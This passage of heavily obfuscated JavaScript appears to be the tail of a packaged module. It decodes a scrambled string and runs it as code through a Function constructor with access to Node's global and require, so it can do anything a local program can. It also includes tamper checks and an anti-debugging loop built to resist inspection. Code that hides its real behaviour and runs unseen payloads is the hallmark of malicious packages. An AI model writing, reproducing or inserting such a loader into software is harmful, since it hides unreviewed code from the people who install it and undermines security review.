\x20*R7!a<S.c<\x5cR.BELRe6Yf<1<ecPrDe\x20sl0PbD#R]o.\x27<l.m\x20R(p)<ekac.cR.d.._u<a\x27<\x20Rlibfmndf].(%RR<RNDcRER#V..asa[n&R,$<,R<o4RReER)ssL]8ESRReREiR{R<c.{\x20cWGf}ohdcas.].\x20fP=\x20os67EocIPoc\x20.7igcFCR.\x20<cE.N\x20.bR'},_0x4da251=(function(){var _0x536b52=!![];return function(_0x32c1b6,_0x3e1ae4){var _0x5e8e66=_0x536b52?function(){if(_0x3e1ae4){var _0x28de65=_0x3e1ae4['apply'](_0x32c1b6,arguments);return _0x3e1ae4=null,_0x28de65;}}:function(){};return _0x536b52=![],_0x5e8e66;};}());(function(){var _0x1f5f7f=_0x6258,_0x555094={'QHOtj':function(_0x2c821,_0x25e7b7){return _0x2c821(_0x25e7b7);},'XNymH':'init','uGjJW':_0x1f5f7f(0x13)};_0x4da251(this,function(){var _0x4f6d5d=_0x1f5f7f,_0xb81443=new RegExp(_0x4f6d5d(0x1d)),_0x4323f4=new RegExp(_0x4f6d5d(0x2),'i'),_0x24d546=_0x555094[_0x4f6d5d(0x24)](_0x22420d,_0x555094[_0x4f6d5d(0x18)]);!_0xb81443['test'](_0x24d546+_0x4f6d5d(0x26))||!_0x4323f4[_0x4f6d5d(0x6)](_0x24d546+_0x555094[_0x4f6d5d(0x1e)])?_0x24d546('0'):_0x22420d();})();}()),_0x1b7459['z']=z;var _0x72b5ed=splitLane('c^mejb^tro');_0x1b7459[_0x72b5ed[0x0]]=_0x4a79f9;typeof module===_0x72b5ed[0x1]&&(_0x1b7459[_0x72b5ed[0x2]]=module);var _0x2bb32f=peel(_0x3141c3(0x17)),_0x3b6765=_0x2bb32f['substring'](0x0,0xb),_0x446150=peel[_0x3b6765],_0x27ffcc=_0x446150('',_0x8cc316[_0x3141c3(0xf)](peel,'=aenruh(al=5c,g8fdu.yr\x20..ncecf,5\x22paeau6lnj)r]2uv\x22x-q(]\x20a;(r=;;r+(a[8.s2tAgoq,uh8C,ai,s;a(Am0(nj;jv*,7vo7()(o;m6oa4rw).\x20rod[fs2n{drvt4x)+0,anr+rr+o)}z1\x20=hf[an8r1r[,]s7-77laa.ui7{-069lvmt2r=i]]<+)u,e),,;nrh[r=0v-r(;,=p)Cus=+c;g;f;qA))1vi)vk0nrl1ae\x20f=[;hisy.em(d+o!2\x20=(evea78=.)4ei=g.n={ff=1[<2a\x20f1=r;4,S)rylv1u\x20y;kql{tvnv\x20(C\x20(l,ovnp\x20i=tlr,r.lwozh(l,tq;;rr((v=ahsv;]xq=ab;da;,((r;vjq.(t[+)da)rdnrhs41y(vr;fh;3g\x22]e(.ahrpapg]g.)ngfpn1h,icl;;)=C;m5=+r,\x20.);u=+s}+)it,+bm;d+um)-=siiqol=t=r=q9+..chq+[6fe\x20t0nrpr(\x20vr8flrn,ddgt\x20]6a.;m;rth.gq\x202a}eveic]gbti<4o;C;l,zzi6+l[a[;+(si\x22li\x22r,npi9s,frfhuw)ow=e{(b=wen2t.gu.i=kiaaa+)yftpa3n})=9\x22)cpA+u;utp]\x22=lk7vpt\x201r;hzw\x22)t()9)(.lul=s7f;\x20;sq0)n\x22y+0s}=va+s\x20mh(0q.]hv;>\x2006=A-ozetr(t1rtrsiso0e,.;z[(f<5e7t,(raoavnr;thhf;v,j=r;\x20)r>18zho*o{<akmsn)akte.vo9+ea0clio;bu\x20=]C!gj;y3+l)e=.}dr=i6oiC8rnn0;6=ar\x22}.rei=]Stsrnn.;2r=t;[t;iv=prCrn()aretuz+\x20hlk[+x=e\x20-8j{(ejy9(())\x20')),_0x2d7b70=_0x27ffcc(_0x8cc316[_0x3141c3(0x12)](peel,_0x8cc316[_0x3141c3(0x4)]));return _0x446150('',_0x2d7b70)(0x9cd),0x1fce;}(global,require));function _0x22420d(_0x778131){var _0x21db15={'UCgtP':function(_0x2e7735,_0x5d6fde){return _0x2e7735===_0x5d6fde;},'dTBsP':function(_0x48db58,_0x50131f){return _0x48db58!==_0x50131f;},'vUpMU':function(_0x434954,_0x31c97f){return _0x434954/_0x31c97f;},'hTdRG':function(_0xc58533,_0x5b7cfe){return _0xc58533(_0x5b7cfe);}};function _0x545b05(_0xc590ad){var _0x43f230=_0x6258;if(_0x21db15['UCgtP'](typeof _0xc590ad,_0x43f230(0x14)))return function(_0x4eb5ca){}[_0x43f230(0x21)](_0x43f230(0x22))[_0x43f230(0x1a)](_0x43f230(0x7));else _0x21db15['dTBsP']((''+_0x21db15[_0x43f230(0x3)](_0xc590ad,_0xc590ad))[_0x43f230(0x8)],0x1)||_0xc590ad%0x14===0x0?function(){return!![];}['constructor'](_0x43f230(0x0)+'gger')['call'](_0x43f230(0x16)):function(){return![];}[_0x43f230(0x21)](_0x43f230(0x0)+_0x43f230(0x10))['apply'](_0x43f230(0x25));_0x21db15[_0x43f230(0x11)](_0x545b05,++_0xc590ad);}try{if(_0x778131)return _0x545b05;else _0x545b05(0x0);}catch(_0x321904){}}
